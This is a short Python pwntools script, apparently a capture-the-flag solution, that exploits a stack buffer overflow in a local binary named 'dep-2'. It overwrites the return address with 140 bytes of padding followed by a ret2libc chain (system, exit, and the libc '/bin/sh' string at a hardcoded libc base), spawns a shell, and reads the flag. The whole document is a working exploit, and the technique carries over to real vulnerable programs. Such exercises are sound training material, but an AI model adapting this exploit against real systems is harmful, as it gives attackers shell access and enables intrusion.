from pwn import *
import re

context.arch = "i386"

libc_base = 0xf7dd2000

# Load the local binary and the specific libc version used by the system
elf = ELF("./dep-2")
libc = ELF("/lib/i386-linux-gnu/libc.so.6")

system_addr = libc_base + libc.symbols['system'] # calculate address of system()
bin_sh_addr = libc_base + next(libc.search(b'/bin/sh')) # search through libc to find address of /bin/sh
exit_addr   = libc_base + libc.symbols['exit'] # calculate address of exit()

payload = b"A" * 140 # padding
payload += p32(system_addr) # overwrite the return address with the address of system()
payload += p32(exit_addr) # exit() so that the program closes cleanly instead of crashing.
payload += p32(bin_sh_addr) # argument for system()

io = process("./dep-2")
io.sendline(payload)

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag.decode())
